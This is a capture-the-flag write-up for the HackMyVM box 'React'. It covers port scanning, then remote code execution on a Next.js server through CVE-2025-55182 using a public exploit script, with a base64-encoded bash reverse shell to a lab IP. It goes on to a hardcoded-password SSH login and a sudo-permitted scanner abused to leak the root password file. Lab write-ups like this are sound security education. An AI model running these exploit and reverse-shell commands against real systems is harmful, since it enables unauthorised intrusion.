# React — HackMyVM Writeup

**Platform:** HackMyVM  
**Difficulty:** Medium  
**OS:** Linux (Debian)  

---

## Enumeration

```bash
nmap -sV -sC -p- -T4 --min-rate 5000 172.20.10.3
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH (Debian)
80/tcp   open  http    Apache/2.4.62 (Debian)
3000/tcp open  http    Next.js
```

Hostname: `thefinals.hmv`

```bash
echo "172.20.10.3 thefinals.hmv" | sudo tee -a /etc/hosts
```

**Port 80** — a Chinese-language network diagnostic tool (ping / traceroute). Classic command injection candidate, but sanitized.

**Port 3000** — default Next.js landing page. Vulnerable to CVE-2025-55182.

---

## Foothold — CVE-2025-55182 (React2Shell)

**CVE-2025-55182** is a critical (CVSS 10.0) unauthenticated RCE vulnerability in React Server Components. It exploits prototype pollution in the RSC Flight protocol via a crafted `multipart/form-data` POST request. No authentication required.

**Affected versions:**
- Next.js ≥ 14.3.0-canary.77, all 15.x and 16.x with App Router
- React 19.0, 19.1.0, 19.1.1, 19.2.0

```bash
git clone https://github.com/Chocapikk/CVE-2025-55182
cd CVE-2025-55182
pip3 install -r requirements.txt --break-system-packages
```

Verify RCE:

```bash
python3 exploit.py -u http://172.20.10.3:3000 -c "id"
# Success
# uid=1000(bot) gid=1000(bot) groups=1000(bot)
```

Reverse shell via base64-encoded payload:

```bash
# Terminal 1 — listener
nc -lvnp 4446

# Terminal 2 — encode and fire
echo "bash -i >& /dev/tcp/172.20.10.5/4446 0>&1" | base64
# YmFzaCAtaSA+JiAvZGV2L3RjcC8xNzIuMjAuMTAuNS80NDQ2IDA+JjEK

python3 exploit.py -u http://172.20.10.3:3000 \
  -c "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xNzIuMjAuMTAuNS80NDQ2IDA+JjEK | base64 -d | bash"
```

Shell received. Upgrade TTY:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
```

---

## User Flag

Credentials found in `/opt/target/start.sh`:

```bash
cat /opt/target/start.sh
# export BOTPASSWORD=lMmqr98vg3Ke1Mu4hJwN
```

SSH in with the password:

```bash
ssh bot@172.20.10.3
# password: lMmqr98vg3Ke1Mu4hJwN

cat ~/user.txt
# flag{user-4bb58d8876c0423d7f759a4d2dfa9cac}
```

---

## Privilege Escalation

```bash
sudo -l
```

```
User bot may run the following commands on React:
    (ALL) NOPASSWD: /opt/react2shell/scanner.py
    (ALL) NOPASSWD: /usr/bin/rm -rf /
```

The `rm -rf /` is a troll. Focus on `scanner.py`.

Inspecting `/usr/bin/check_key` with `strings`:

```bash
strings /usr/bin/check_key
# /opt/key
# cp /root/Reactrootpass.txt /opt
```

The binary reads a key from `/opt/key` and if it matches, copies the root password file to `/opt`. The scanner can read arbitrary files via its `-l` flag when run as root:

```bash
sudo /opt/react2shell/scanner.py -l /root/Reactrootpass.txt
```

The scanner treats each line as a host to scan, leaking the content in the error output:

```
[ERROR] To75CuOTHLA7BMmH5Puv - Connection Error: ...Failed to resolve 'to75cuothla7bmmh5puv'...
```

Root password extracted: `To75CuOTHLA7BMmH5Puv`

```bash
ssh root@172.20.10.3
# password: To75CuOTHLA7BMmH5Puv

cat /root/root.txt
# flag{root-bc29a7159b63b18dc294002be32e1c22}
```

---

## Summary

| Step | Detail |
|------|--------|
| Initial access | CVE-2025-55182 — unauthenticated RCE in Next.js RSC |
| Credentials | Hardcoded password in `start.sh` |
| Privesc | `sudo scanner.py -l` leaks arbitrary file contents via DNS error |
| User flag | `flag{user-4bb58d8876c0423d7f759a4d2dfa9cac}` |
| Root flag | `flag{root-bc29a7159b63b18dc294002be32e1c22}` |